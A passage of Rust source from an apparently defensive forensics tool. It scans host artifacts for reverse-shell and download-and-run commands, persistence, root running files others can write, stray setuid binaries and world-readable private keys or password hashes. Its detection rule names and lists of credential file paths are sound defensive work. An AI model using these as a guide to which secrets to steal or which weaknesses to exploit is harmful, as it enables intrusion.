//! The detection pass of `analyze`: every parsed record against every detector.
//!
//! Four things look at a record:
//!
//! * the command classifier (`threat`), on every artifact that holds a command line: shell
//!   histories, sudo, audit `EXECVE`, process listings, cron, systemd, boot and login scripts;
//! * the persistence checks of `persistence-hunter`;
//! * execution joins: what root is set to run (cron, systemd, boot scripts, sudo rules),
//!   joined to the owner and mode of the file it runs, from the collection's file listing;
//! * rules (`rules`): the built-in pack, the user's, Sigma, and IOC lists.
//!
//! Web and proxy logs are also counted per client, because one request answered `503` is
//! nothing and nine hundred from one address is a finding.

use crate::coverage::Period;
use crate::findings::Finding;
use crate::hunt::{check_hits, Joins};
use crate::hunt_checks::{segments, Severity};
use crate::rules::{Iocs, RuleSet};
use crate::schema;
use crate::threat::{self, Confidence, Level};
use serde_json::{json, Value};
use std::collections::{BTreeMap, HashMap, HashSet};

/// The most findings one check may add for one host. The rest are counted, not written.
const MAX_PER_CHECK: u32 = 500;
/// How many distinct clients are tracked for one log before new ones are no longer added.
const MAX_CLIENTS: usize = 200_000;
/// Distinct request paths counted for one client: enough for "most requested", and bounded.
const MAX_CLIENT_PATHS: usize = 16;
/// Records kept as examples in the one finding an indicator gets on a host.
const IOC_EXAMPLES: usize = 5;

/// Owner and mode of a file or directory on the host.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct Meta {
    /// Permission bits, with setuid, setgid and sticky.
    pub mode: u32,
    pub uid: u32,
    pub gid: u32,
    /// Where it is known from, for the finding's reasoning.
    pub origin: &'static str,
}

/// Permission bits of `-rwxr-sr-t`. `None` for a symbolic link (its own mode says nothing).
fn mode_of_listing(text: &str) -> Option<u32> {
    let bytes = text.as_bytes();
    if bytes.len() != 10 || bytes[0] == b'l' {
        return None;
    }
    let mut mode = 0;
    for (i, &c) in bytes[1..].iter().enumerate() {
        let bit = 1 << (8 - i);
        match (i % 3, c) {
            (_, b'r') | (_, b'w') | (2, b'x') => mode |= bit,
            (2, b's') => mode |= bit | if i == 2 { 0o4000 } else { 0o2000 },
            (2, b'S') => mode |= if i == 2 { 0o4000 } else { 0o2000 },
            (2, b't') => mode |= bit | 0o1000,
            (2, b'T') => mode |= 0o1000,
            _ => {}
        }
    }
    Some(mode)
}

fn text<'a>(record: &'a Value, field: &str) -> &'a str {
    record.get(field).and_then(Value::as_str).unwrap_or("")
}

/// The absolute paths a command line runs: programs named by path and the scripts handed to
/// interpreters.
fn executed_paths(command: &str) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    for segment in segments(command) {
        for path in segment.runs() {
            let path = path.trim_start_matches(['-', '@', '+', '!', ':']);
            if path.starts_with('/')
                && !path.starts_with("/proc/")
                && !path.starts_with("/dev/")
                && !out.iter().any(|p| p == path)
            {
                out.push(crate::hunt_checks::resolve_path(path));
            }
        }
    }
    out
}

/// What a record sets up to run, and as whom.
struct Execution {
    /// The account it runs as, when the record or its place says; empty when unknown.
    user: String,
    technique: &'static str,
    /// How it runs, for the reasoning: "a cron job", "a systemd service".
    what: &'static str,
    commands: Vec<String>,
}

fn execution(record: &Value) -> Option<Execution> {
    let path = text(record, "source_path");
    let own = |field: &str| record.get(field).and_then(Value::as_str).filter(|s| !s.is_empty()).map(str::to_string);
    match text(record, "artifact") {
        "cron" if text(record, "kind") == "job" => {
            // A user's crontab is named after the user; the system tables name the user per job.
            let spool = path.contains("spool/cron") || path.contains("cron/tabs");
            let user = own("user").unwrap_or_else(|| {
                if spool {
                    path.rsplit('/').next().unwrap_or("").to_string()
                } else {
                    "root".into()
                }
            });
            Some(Execution {
                user,
                technique: "T1053.003",
                what: "a cron job",
                commands: own("command").into_iter().collect(),
            })
        }
        "anacron" if text(record, "kind") == "job" => Some(Execution {
            user: "root".into(),
            technique: "T1053.003",
            what: "an anacron job",
            commands: own("command").into_iter().collect(),
        }),
        "systemd-units" => {
            let user_unit = path.contains("/systemd/user/") || path.contains(".config/systemd");
            let user = own("run_user").unwrap_or_else(|| if user_unit { String::new() } else { "root".into() });
            let commands: Vec<String> = ["exec_start", "exec_start_pre", "exec_start_post", "exec_stop", "exec_reload"]
                .iter()
                .filter_map(|f| own(f))
                .collect();
            (!commands.is_empty()).then_some(Execution {
                user,
                technique: "T1543.002",
                what: "a systemd unit",
                commands,
            })
        }
        "rc-local" => Some(Execution {
            user: "root".into(),
            technique: "T1037.004",
            what: "a boot script",
            commands: own("text").into_iter().collect(),
        }),
        "shell-profiles" => {
            let user =
                if path.starts_with("etc/") || path.starts_with("root/") { "root".to_string() } else { String::new() };
            Some(Execution {
                user,
                technique: "T1546.004",
                what: "a login script",
                commands: own("text").into_iter().collect(),
            })
        }
        "sudoers" if text(record, "kind") != "defaults" => {
            let run_as = text(record, "run_as");
            let as_root = run_as.is_empty() || run_as.split([',', ':', ' ']).any(|u| u == "root" || u == "ALL");
            let who = text(record, "who");
            let commands: Vec<String> = text(record, "commands")
                .split(',')
                .map(str::trim)
                .filter(|c| c.starts_with('/'))
                .map(str::to_string)
                .collect();
            (as_root && who != "root" && !commands.is_empty()).then_some(Execution {
                user: "root".into(),
                technique: "T1548.003",
                what: "a sudo rule",
                commands,
            })
        }
        _ => None,
    }
}

/// Every match of one indicator on one host: counted, with a few records kept as examples.
#[derive(Default)]
struct IocHits {
    note: String,
    total: u64,
    inside: u64,
    outside: u64,
    untimed: u64,
    first: String,
    last: String,
    first_inside: String,
    last_inside: String,
    artifacts: BTreeMap<String, u64>,
    /// Up to [`IOC_EXAMPLES`] records, those inside the period first.
    examples: Vec<(bool, Finding)>,
}

/// The same thing found again and again on one host (a program run from a hidden path, one
/// command in several logs): the earliest record, and how many there are.
struct Repeated {
    finding: Finding,
    runs: u64,
    first: String,
    last: String,
    /// How many of the records each artifact holds.
    sources: BTreeMap<String, u64>,
    /// True when the records are runs of one program rather than one command line.
    program: bool,
}

/// What stands for the Qualys scanner's commands, which all differ by a serial number.
const QUALYS_WRAPPER: &str = "the Qualys scanner's command wrapper";

/// A command line as the key of its repeats: process ids differ from run to run.
fn command_key(command: &str) -> String {
    let mut out = String::with_capacity(command.len());
    let mut rest = command;
    while let Some(at) = rest.find("/proc/") {
        let (head, tail) = rest.split_at(at + 6);
        out.push_str(head);
        let digits = tail.bytes().take_while(u8::is_ascii_digit).count();
        if digits > 0 && tail[digits..].starts_with('/') {
            out.push_str("<pid>");
        } else {
            out.push_str(&tail[..digits]);
        }
        rest = &tail[digits..];
    }
    out.push_str(rest);
    out.split_whitespace().collect::<Vec<_>>().join(" ")
}

/// The path inside a container image layer or a container's file system, when `path` lies in
/// one (`.../overlay2/<id>/diff/usr/bin/su` is the image's `/usr/bin/su`).
fn inside_container_layer(path: &str) -> Option<&str> {
    for (store, roots) in [
        ("/overlay2/", &["/diff/", "/merged/"][..]),
        ("/overlay/", &["/diff/", "/merged/"][..]),
        ("/snapshots/", &["/fs/"][..]),
    ] {
        // Every place the store's name stands, one after another (`snapshots/snapshots/6/fs`).
        let places = path.char_indices().filter(|(at, _)| path[*at..].starts_with(store));
        for (at, _) in places {
            let below = &path[at + store.len()..];
            // One name (the layer's id), then the root of the layer.
            let Some(slash) = below.find('/') else { continue };
            for root in roots {
                if below[slash..].starts_with(root) {
                    return Some(&below[slash + root.len() - 1..]);
                }
            }
        }
    }
    None
}

/// A file that makes something run or lets someone in, by its path: what it is, the ATT&CK
/// technique, and whether a change to it is serious by itself.
fn persistence_path(path: &str) -> Option<(&'static str, &'static str, bool)> {
    let name = path.rsplit('/').next().unwrap_or(path);
    if path.contains("/.ssh/") && matches!(name, "authorized_keys" | "authorized_keys2") {
        return Some(("the keys that may log in to the account", "T1098.004", path.starts_with("/root/")));
    }
    if let Some(below) = path.strip_prefix("/etc/systemd/system/") {
        let unit = [".service", ".timer", ".socket", ".path"].iter().any(|suffix| name.ends_with(suffix));
        let drop_in = below.contains(".d/") && name.ends_with(".conf");
        return (unit || drop_in).then_some(("a systemd unit", "T1543.002", false));
    }
    if matches!(path, "/etc/ld.so.preload") {
        return Some(("the list of libraries loaded into every program", "T1574.006", true));
    }
    if matches!(path, "/etc/crontab" | "/etc/rc.local" | "/etc/rc.d/rc.local") {
        let cron = path == "/etc/crontab";
        return Some((
            if cron { "a cron table" } else { "a boot script" },
            if cron { "T1053.003" } else { "T1037.004" },
            false,
        ));
    }
    if path.starts_with("/etc/cron.d/") || path.starts_with("/var/spool/cron/") {
        return Some(("a cron table", "T1053.003", false));
    }
    if path == "/etc/sudoers" || path.starts_with("/etc/sudoers.d/") {
        return Some(("the sudo rules", "T1548.003", false));
    }
    if path.starts_with("/etc/profile.d/") && name.ends_with(".sh") {
        return Some(("a login script", "T1546.004", false));
    }
    None
}

/// How long before the newest file of a collection a change to a persistence file is reported,
/// when no period was given.
const RECENT_DAYS: i64 = 30;

/// Hidden directories that development tools install themselves in and run from.
const TOOL_DIRECTORIES: [&str; 12] = [
    "/.vscode-server/",
    "/.vscode-server-insiders/",
    "/.cursor-server/",
    "/.windsurf-server/",
    "/.vscode/",
    "/.nvm/",
    "/.cargo/bin/",
    "/.rustup/",
    "/.pyenv/",
    "/.sdkman/",
    "/.local/bin/",
    "/.dotnet/",
];

/// Where a request lies against the period, and so whether a per-client count takes it.
#[derive(Clone, Copy, PartialEq)]
enum Placed {
    Inside,
    Outside,
}

#[derive(Default)]
struct Client {
    /// Requests outside the requested period: counted here and in nothing else.
    outside: u64,
    outside_first: String,
    outside_last: String,
    total: u64,
    server_errors: u64,
    no_server: u64,
    connection_errors: u64,
    first: String,
    last: String,
    statuses: BTreeMap<u64, u64>,
    states: BTreeMap<String, u64>,
    paths: HashMap<String, u64>,
}

#[derive(Default)]
struct WebLog {
    total: u64,
    statuses: BTreeMap<u64, u64>,
    no_server: u64,
    connection_errors: u64,
    first: String,
    last: String,
    /// The same counts for the requests inside the period (all of them without a period).
    inside_total: u64,
    inside_no_server: u64,
    inside_first: String,
    inside_last: String,
    clients: HashMap<String, Client>,
    clients_dropped: bool,
}

fn stamp(first: &mut String, last: &mut String, time: &str) {
    if !time.is_empty() {
        if first.is_empty() || time < first.as_str() {
            *first = time.to_string();
        }
        if time > last.as_str() {
            *last = time.to_string();
        }
    }
}

/// A file that holds a private key or password hashes, going by its path alone.
fn secret_path(path: &str) -> Option<&'static str> {
    // Documentation and samples, and the DNSSEC trust anchors, which are public keys.
    const NOT_SECRETS: [&str; 16] = [
        "/unbound/",
        "/trusted-key.key",
        "/bind.keys",
        "/dnssec",
        "/usr/share/",
        "/usr/lib",
        "/usr/src/",
        "/proc/",
        "/sys/",
        "/doc/",
        "/docs/",
        "/test",
        "/example",
        "/sample",
        "/node_modules/",
        "/site-packages/",
    ];
    let name = path.rsplit('/').next().unwrap_or(path);
    match path {
        "/etc/shadow" | "/etc/gshadow" | "/etc/security/opasswd" | "/etc/master.passwd" => {
            return Some("password hashes")
        }
        _ => {}
    }
    if NOT_SECRETS.iter().any(|part| path.contains(part)) {
        return None;
    }
    if matches!(name, "id_rsa" | "id_dsa" | "id_ecdsa" | "id_ed25519" | "id_ecdsa_sk" | "id_ed25519_sk") {
        return Some("an SSH private key");
    }
    if name.starts_with("ssh_host_") && name.ends_with("_key") {
        return Some("an SSH host private key");
    }
    if name.ends_with(".keytab") {
        return Some("a Kerberos keytab");
    }
    if name.ends_with(".jceks") || name.ends_with(".kdbx") {
        return Some("a credential store");
    }
    let lower = name.to_ascii_lowercase();
    if lower.ends_with(".key") && !lower.ends_with(".pub.key") && !lower.ends_with(".public.key") {
        return Some("a private key, by its name");
    }
    if lower.ends_with(".pem") && (path.contains("/private/") || lower.contains("privkey") || lower.contains("private"))
    {
        return Some("a private key, by its name");
    }
    None
}

fn span(first: &str, last: &str) -> Option<f64> {
    let (a, b) = (crate::timeline::parse_time(first).ok()?, crate::timeline::parse_time(last).ok()?);
    Some((b - a) as f64 / 1e9)
}

pub struct Detector<'a> {
    pub joins: Joins,
    rules: &'a RuleSet,
    iocs: &'a Iocs,
    period: Period,
    /// Owner and mode of a path the collection holds itself, when no listing names it.
    lookup: &'a dyn Fn(&str, &str) -> Option<Meta>,
    /// When each parsed input was last written: (host, artifact, input path).
    modified: HashMap<(String, String, String), String>,
    wanted: HashSet<(String, String)>,
    /// The paths of `wanted` alone, to test a listing line before parsing it.
    wanted_paths: HashSet<String>,
    /// Wanted paths the listing holds as symbolic links: what lies below one is not looked
    /// up under that name, so nothing is said about it.
    links: HashSet<(String, String)>,
    facts: HashMap<(String, String), Meta>,
    /// Hosts whose collection has a file listing: only there is "not listed" a claim.
    listed: HashSet<String>,
    emitted: HashMap<(String, String), u32>,
    pub suppressed: BTreeMap<String, u64>,
    pub rule_matches: BTreeMap<String, u64>,
    pub ioc_matches: BTreeMap<String, u64>,
    ioc_hits: BTreeMap<(String, String), IocHits>,
    /// (host, check, program or command) of the findings that are reported once however often
    /// they recur.
    repeated: BTreeMap<(String, String, String), Repeated>,
    /// How many distinct entries of `repeated` a check has on a host.
    distinct: HashMap<(String, String), u32>,
    /// The newest time any input of a host was written: about when it was collected.
    collected: HashMap<String, String>,
    /// Where every single indicator match is written, when that was asked for.
    ioc_details: Option<Box<dyn std::io::Write + 'a>>,
    web: BTreeMap<(String, String), WebLog>,
    /// True when a rule other than the built-in ones reads file-listing records, so that
    /// every one of them has to be evaluated.
    listing_rules: bool,
}

impl<'a> Detector<'a> {
    pub fn new(
        rules: &'a RuleSet,
        iocs: &'a Iocs,
        period: Period,
        lookup: &'a dyn Fn(&str, &str) -> Option<Meta>,
        modified: HashMap<(String, String, String), String>,
    ) -> Self {
        let listing_rules =
            rules.rules.iter().any(|r| r.origin != crate::rules::Origin::Builtin && r.applies_to("bodyfile"));
        let mut collected: HashMap<String, String> = HashMap::new();
        for ((host, _, _), time) in &modified {
            let newest = collected.entry(host.clone()).or_default();
            if time > newest {
                newest.clone_from(time);
            }
        }
        Detector {
            joins: Joins::default(),
            rules,
            iocs,
            period,
            lookup,
            modified,
            wanted: HashSet::new(),
            wanted_paths: HashSet::new(),
            links: HashSet::new(),
            facts: HashMap::new(),
            listed: HashSet::new(),
            emitted: HashMap::new(),
            suppressed: BTreeMap::new(),
            rule_matches: BTreeMap::new(),
            ioc_matches: BTreeMap::new(),
            ioc_hits: BTreeMap::new(),
            repeated: BTreeMap::new(),
            distinct: HashMap::new(),
            collected,
            ioc_details: None,
            web: BTreeMap::new(),
            listing_rules,
        }
    }

    /// Writes every indicator match to `out` as a finding of its own, beside the one
    /// finding per indicator and host.
    pub fn write_ioc_details(&mut self, out: Box<dyn std::io::Write + 'a>) {
        self.ioc_details = Some(out);
    }

    /// Where a time lies against the period; a record without a readable time counts as inside.
    fn placed(&self, time: &str) -> Placed {
        if self.period.start.is_none() && self.period.end.is_none() {
            return Placed::Inside;
        }
        match crate::timeline::parse_time(time) {
            Ok(at) if self.period.start.is_some_and(|s| at < s) || self.period.end.is_some_and(|e| at >= e) => {
                Placed::Outside
            }
            _ => Placed::Inside,
        }
    }

    /// The artifacts the first pass reads: what other records are joined to.
    pub const FIRST_PASS: [&'static str; 11] = [
        "systemd-enablement",
        "systemd-units",
        "passwd",
        "cron",
        "anacron",
        "rc-local",
        "shell-profiles",
        "sudoers",
        "init-d",
        "cron-scripts",
        "at-jobs",
    ];

    /// First pass: enablement and account facts, and the paths root is set to run.
    pub fn collect(&mut self, record: &Value) {
        self.joins.collect(record);
        let host = text(record, "host");
        if let Some(execution) = execution(record) {
            for path in execution.commands.iter().flat_map(|c| executed_paths(c)) {
                // The file and every directory above it: the parent for its mode, the rest to
                // see a symbolic link on the way (`/bin` on a merged-`/usr` system).
                let mut at = path.as_str();
                while !at.is_empty() {
                    if self.wanted_paths.insert(at.to_string()) | self.wanted.insert((host.to_string(), at.to_string()))
                    {
                        at = at.rsplit_once('/').map_or("", |(parent, _)| parent);
                    } else {
                        break;
                    }
                }
            }
        }
        // Scripts in cron and init directories carry their own owner and mode.
        if matches!(text(record, "artifact"), "init-d" | "cron-scripts") {
            if let Ok(mode) = u32::from_str_radix(text(record, "mode"), 8) {
                let meta = Meta {
                    mode: mode & 0o7777,
                    uid: record["uid"].as_u64().unwrap_or(0) as u32,
                    gid: record["gid"].as_u64().unwrap_or(0) as u32,
                    origin: "the collected file",
                };
                self.facts.insert((host.to_string(), format!("/{}", text(record, "source_path"))), meta);
            }
        }
    }

    /// True when a line of the file listing has to be parsed at all: most of a listing of
    /// millions of files is of no interest to any detector.
    pub fn wants_listing_line(&self, line: &[u8]) -> bool {
        self.listing_rules
            || memchr::memmem::find(line, b"\"suid\":true").is_some()
            || memchr::memmem::find(line, b"\"sgid\":true").is_some()
            || memchr::memmem::find(line, b"\"world_writable\":true").is_some()
            || self.path_of_line(line).is_some_and(|path| {
                self.wanted_paths.contains(path) || secret_path(path).is_some() || persistence_path(path).is_some()
            })
    }

    fn path_of_line<'l>(&self, line: &'l [u8]) -> Option<&'l str> {
        let at = memchr::memmem::find(line, b"\"path\":\"")? + 8;
        let end = memchr::memchr(b'"', &line[at..])?;
        std::str::from_utf8(&line[at..at + end]).ok()
    }

    /// Second pass over the file listing, before the other records: owner and mode of the
    /// paths the first pass asked for.
    pub fn listing(&mut self, record: &Value) {
        let host = text(record, "host");
        if !self.listed.contains(host) {
            self.listed.insert(host.to_string());
        }
        let key = (host.to_string(), text(record, "path").to_string());
        if !self.wanted.contains(&key) {
            return;
        }
        match mode_of_listing(text(record, "mode")) {
            Some(mode) => {
                let meta = Meta {
                    mode,
                    uid: record["uid"].as_u64().unwrap_or(0) as u32,
                    gid: record["gid"].as_u64().unwrap_or(0) as u32,
                    origin: "the file listing",
                };
                self.facts.insert(key, meta);
            }
            None => {
                self.links.insert(key);
            }
        }
    }

    /// Says that the host's collection has a file listing, so that a path it does not hold
    /// can be called missing.
    pub fn has_listing(&mut self, host: &str) {
        self.listed.insert(host.to_string());
    }

    /// True when `path` or a directory above it is a symbolic link in the listing.
    fn through_link(&self, host: &str, path: &str) -> bool {
        let mut at = path;
        while !at.is_empty() {
            if self.links.contains(&(host.to_string(), at.to_string())) {
                return true;
            }
            at = at.rsplit_once('/').map_or("", |(parent, _)| parent);
        }
        false
    }

    fn meta(&self, host: &str, path: &str) -> Option<Meta> {
        self.facts.get(&(host.to_string(), path.to_string())).copied().or_else(|| (self.lookup)(host, path))
    }

    /// Adds the finding unless its check has already written its share for the host.
    fn push(&mut self, out: &mut Vec<Finding>, mut finding: Finding) {
        let count = self.emitted.entry((finding.id.clone(), finding.host.clone())).or_default();
        *count += 1;
        if *count > MAX_PER_CHECK {
            *self.suppressed.entry(finding.id.clone()).or_default() += 1;
            return;
        }
        if let Some(time) = finding.time.as_deref().and_then(|t| crate::timeline::parse_time(t).ok()) {
            if self.period.start.is_some() || self.period.end.is_some() {
                finding.in_period =
                    Some(self.period.start.is_none_or(|s| time >= s) && self.period.end.is_none_or(|e| time < e));
            }
        }
        out.push(finding);
    }

    /// A record with no time of its own is bounded by when its file was last written.
    fn bound_time(&self, finding: &mut Finding) {
        if finding.time.is_some() {
            return;
        }
        let key = (finding.host.clone(), finding.artifact.clone(), finding.source_path.clone());
        finding.time_note = match self.modified.get(&key) {
            Some(modified) => format!("the record has no time of its own; its file was last written {modified}, so it is from then or earlier"),
            None => "the record has no time of its own".into(),
        };
    }

    fn commands(&mut self, record: &Value, persistence: bool) {
        let artifact = text(record, "artifact");
        // Process accounting keeps the program name only, and a cron line that sets a variable runs nothing.
        if artifact == "pacct" || matches!(artifact, "cron" | "anacron") && text(record, "kind") != "job" {
            return;
        }
        let Some(command) = schema::command_line(record) else { return };
        for hit in threat::classify(command) {
            // The persistence checks already report these for what they read.
            let shared = matches!(
                hit.id,
                "command-reverse-shell"
                    | "command-download-execute"
                    | "command-encoded-payload"
                    | "command-inline-payload"
                    | "command-runs-from-temp"
                    | "command-runs-hidden-path"
            );
            if persistence && shared {
                continue;
            }
            let mut finding = Finding::of_record(record, "command");
            finding.id = hit.id.to_string();
            finding.severity = hit.level;
            finding.confidence = hit.confidence;
            finding.category = hit.category.to_string();
            finding.technique = hit.technique.to_string();
            finding.tactic = hit.tactic.to_string();
            finding.title = hit.title.to_string();
            finding.reasoning = crate::findings::redact(&hit.why).into_owned();
            finding.validation = hit.validate.to_string();
            self.bound_time(&mut finding);
            // A script the cloud agent was given has no time in it: the agent wrote the file
            // when the command arrived.
            if artifact == "cloud-remote-exec" && record["time"].is_null() && finding.time.is_some() {
                finding.time_note =
                    "the time the agent wrote the script file, which is when the command was delivered".into();
            }
            // A program run from a hidden or temporary path is run again and again (a service,
            // an editor's server): one finding per program, with how often, not one per run.
            let by_program = matches!(hit.id, "command-runs-hidden-path" | "command-runs-from-temp");
            if by_program {
                let scanner = command.contains("__QUALYS");
                let program = if scanner {
                    QUALYS_WRAPPER.to_string()
                } else {
                    executed_paths(command)
                        .into_iter()
                        .next()
                        .unwrap_or_else(|| command.split_whitespace().next().unwrap_or("").to_string())
                };
                if scanner {
                    finding.severity = Level::Low;
                    finding.reasoning.push_str(
                        "; the line is one the Qualys vulnerability scanner runs over SSH, which writes each \
                         command's errors to a hidden file under /tmp",
                    );
                } else if hit.id == "command-runs-hidden-path"
                    && TOOL_DIRECTORIES.iter().any(|dir| program.contains(dir))
                {
                    finding.severity = Level::Low;
                    finding.reasoning.push_str(
                        "; the path is the hidden directory a development tool installs itself in, which is where \
                         such a tool runs from and also somewhere a program can be put to pass for one",
                    );
                }
                self.repeat(program, true, finding);
                continue;
            }
            // The same command is often in several logs at once (sudo's own, the auth log, the
            // journal) and is run more than once: one finding for it, with how many records.
            self.repeat(command_key(command), false, finding);
        }
    }

    /// Counts `finding` with the others of its check that have the same `key` on its host;
    /// [`repeated_findings`](Self::repeated_findings) writes one finding for them all.
    fn repeat(&mut self, key: String, program: bool, finding: Finding) {
        let time = finding.time.clone().unwrap_or_default();
        let key = (finding.host.clone(), finding.id.clone(), key);
        match self.repeated.get_mut(&key) {
            Some(seen) => {
                seen.runs += 1;
                *seen.sources.entry(finding.artifact.clone()).or_default() += 1;
                if !time.is_empty() && (seen.first.is_empty() || time < seen.first) {
                    // The earliest record is the one the finding shows.
                    seen.finding = finding;
                }
                stamp(&mut seen.first, &mut seen.last, &time);
            }
            None => {
                // A check that finds more distinct things than it may report stops being kept.
                let distinct = self.distinct.entry((key.0.clone(), key.1.clone())).or_default();
                *distinct += 1;
                if *distinct > MAX_PER_CHECK {
                    *self.suppressed.entry(finding.id.clone()).or_default() += 1;
                    return;
                }
                let sources = BTreeMap::from([(finding.artifact.clone(), 1)]);
                let (first, last) = (time.clone(), time);
                self.repeated.insert(key, Repeated { finding, runs: 1, first, last, sources, program });
            }
        }
    }

    /// One finding for each thing that recurs: a program run from a hidden or temporary path,
    /// a command that is in several records.
    fn repeated_findings(&mut self, out: &mut Vec<Finding>) {
        for ((_, _, key), seen) in std::mem::take(&mut self.repeated) {
            let mut finding = seen.finding;
            if seen.runs > 1 {
                if seen.program {
                    finding.reasoning.push_str(&format!("; {key} was run {} times in the records searched", seen.runs));
                } else {
                    let sources =
                        seen.sources.iter().map(|(artifact, n)| format!("{artifact}: {n}")).collect::<Vec<_>>();
                    finding.reasoning.push_str(&format!(
                        "; the same command is in {} records ({}), which this one finding stands for",
                        seen.runs,
                        sources.join(", ")
                    ));
                }
                if !seen.first.is_empty() {
                    finding.reasoning.push_str(&format!(", from {} to {}", seen.first, seen.last));
                }
                finding.time_note = if finding.time.is_some() {
                    if seen.program {
                        "the first of the runs".into()
                    } else {
                        "the first of the records".into()
                    }
                } else {
                    std::mem::take(&mut finding.time_note)
                };
            }
            self.push(out, finding);
        }
    }

    fn persistence(&mut self, record: &Value, out: &mut Vec<Finding>) -> bool {
        let hits = check_hits(record, &self.joins);
        let any = !hits.is_empty();
        for (check, detail) in hits {
            let mut finding = Finding::of_record(record, "persistence");
            finding.id = check.id.to_string();
            finding.severity = match check.severity {
                Severity::Info => Level::Info,
                Severity::Low => Level::Low,
                Severity::Medium => Level::Medium,
                Severity::High => Level::High,
            };
            finding.confidence = Confidence::Medium;
            finding.category = "persistence".into();
            finding.technique = check.technique.to_string();
            finding.tactic = check.tactic.to_string();
            finding.title = check.title.to_string();
            finding.reasoning = crate::findings::redact(&detail).into_owned();
            finding.validation = "Compare with the package's own file and with a known-good host; see `nixcavate persistence-hunter` for allow-listing".into();
            self.bound_time(&mut finding);
            self.push(out, finding);
        }
        any
    }

    /// What root runs, joined to who can change it.
    fn execution_joins(&mut self, record: &Value, out: &mut Vec<Finding>) {
        let host = text(record, "host").to_string();
        let artifact = text(record, "artifact");
        let mut targets: Vec<(String, &'static str, &'static str)> = Vec::new();
        if matches!(artifact, "init-d" | "cron-scripts") {
            let technique = if artifact == "init-d" { "T1037.004" } else { "T1053.003" };
            targets.push((
                format!("/{}", text(record, "source_path")),
                technique,
                if artifact == "init-d" { "a boot script" } else { "a cron script" },
            ));
        } else if let Some(execution) = execution(record) {
            if execution.user != "root" {
                return;
            }
            for path in execution.commands.iter().flat_map(|c| executed_paths(c)) {
                targets.push((path, execution.technique, execution.what));
            }
        }
        for (path, technique, what) in targets {
            let sudo = what == "a sudo rule";
            let runner = if sudo {
                format!("a sudo rule lets {} run", text(record, "who"))
            } else {
                format!("{what} run as root runs")
            };
            let mut add = |this: &mut Self,
                           id: &str,
                           level: Level,
                           confidence: Confidence,
                           title: &str,
                           reasoning: String| {
                let mut finding = Finding::of_record(record, "execution-join");
                finding.id = id.to_string();
                finding.severity = level;
                finding.confidence = confidence;
                finding.category = "privilege-modification".into();
                finding.technique = technique.to_string();
                finding.tactic = "Privilege Escalation".into();
                finding.title = title.to_string();
                finding.reasoning = reasoning;
                finding.validation = "Read the file and compare it with a known-good copy; its change time in the file listing says when it was last altered; look for who wrote it in shell histories and audit records".into();
                this.bound_time(&mut finding);
                this.push(out, finding);
            };
            let parent =
                path.rsplit_once('/').map(|(dir, _)| if dir.is_empty() { "/" } else { dir }).unwrap_or("/").to_string();
            match self.meta(&host, &path) {
                Some(meta) => {
                    let described = format!(
                        "{path} (mode {:04o}, uid {}, gid {}, from {})",
                        meta.mode, meta.uid, meta.gid, meta.origin
                    );
                    if meta.mode & 0o002 != 0 {
                        add(
                            self,
                            "exec-root-runs-world-writable-file",
                            Level::Critical,
                            Confidence::High,
                            "Root runs a file anyone can change",
                            format!("{runner} {described}: every account on the host can replace what root runs"),
                        );
                    } else if meta.mode & 0o020 != 0 && meta.gid != 0 {
                        add(
                            self,
                            "exec-root-runs-group-writable-file",
                            Level::High,
                            Confidence::High,
                            "Root runs a file a non-root group can change",
                            format!("{runner} {described}: members of group {} can replace what root runs", meta.gid),
                        );
                    } else if meta.uid != 0 {
                        add(
                            self,
                            "exec-root-runs-file-owned-by-other-user",
                            Level::High,
                            Confidence::High,
                            "Root runs a file owned by another account",
                            format!("{runner} {described}: its owner can replace what root runs"),
                        );
                    }
                }
                None if self.listed.contains(&host) && !sudo && !self.through_link(&host, &path) => {
                    add(self, "exec-target-missing", Level::Low, Confidence::Low, "Root is set to run a file that is not on the host", format!("{runner} {path}, which the file listing does not hold: whoever can create it decides what root runs, or it was removed"));
                }
                None => {}
            }
            if let Some(dir) = self.meta(&host, &parent) {
                let sticky = dir.mode & 0o1000 != 0;
                if dir.mode & 0o002 != 0 && !sticky || dir.uid != 0 && !parent.starts_with("/home/") {
                    add(self, "exec-root-runs-file-in-writable-directory", Level::High, Confidence::Medium, "Root runs a file in a directory others can write to", format!("{runner} {path}, in {parent} (mode {:04o}, uid {}, from {}): the file can be swapped for another", dir.mode, dir.uid, dir.origin));
                }
            }
        }
    }

    /// Setuid files outside the directories systems install them to.
    fn setuid(&mut self, record: &Value, out: &mut Vec<Finding>) {
        let (path, mode) = (text(record, "path"), text(record, "mode"));
        if record["suid"] != true || !mode.starts_with('-') {
            return;
        }
        const USUAL: [&str; 16] = [
            "/usr/",
            "/bin/",
            "/sbin/",
            "/lib",
            "/opt/",
            "/snap/",
            "/nix/",
            "/proc/",
            "/sys/",
            "/System/",
            "/Library/",
            "/Applications/",
            "/var/lib/",
            "/run/",
            "/tmp/",
            "/var/tmp/",
        ];
        let temp = crate::hunt_checks::starts_with_temp(path) || path.starts_with("/dev/shm/");
        if USUAL.iter().any(|dir| path.starts_with(dir)) || temp {
            return;
        }
        // A container image has its own /usr/bin: `su` in a layer is where the image keeps it.
        if inside_container_layer(path).is_some_and(|inner| USUAL.iter().any(|dir| inner.starts_with(dir))) {
            return;
        }
        let mut finding = Finding::of_record(record, "execution-join");
        finding.id = "setuid-file-in-unusual-location".into();
        finding.severity = if record["uid"] == 0 { Level::High } else { Level::Medium };
        finding.confidence = Confidence::Medium;
        finding.category = "privilege-modification".into();
        finding.technique = "T1548.001".into();
        finding.tactic = "Privilege Escalation".into();
        finding.title = "Setuid file outside the system directories".into();
        finding.reasoning = format!(
            "{path} has mode {mode} and is owned by uid {}: it runs as its owner for whoever starts it",
            record["uid"]
        );
        finding.validation =
            "Hash the file and compare it with the system shells and with its package; find the chmod that set the bit"
                .into();
        finding.time = record["changed"].as_str().map(str::to_string);
        finding.time_note = "the file's inode change time: when its mode or owner last changed".into();
        self.push(out, finding);
    }

    /// A private key or password-hash file the listing shows as readable by every account.
    fn exposed_secret(&mut self, record: &Value, out: &mut Vec<Finding>) {
        let path = text(record, "path");
        let Some(what) = secret_path(path) else { return };
        let Some(mode) = mode_of_listing(text(record, "mode")).filter(|_| text(record, "mode").starts_with('-')) else {
            return;
        };
        if mode & 0o004 == 0 || record["size"].as_u64() == Some(0) {
            return;
        }
        let hashes = what == "password hashes";
        let mut finding = Finding::of_record(record, "execution-join");
        finding.id = "secret-file-world-readable".into();
        finding.severity = if hashes { Level::Critical } else { Level::High };
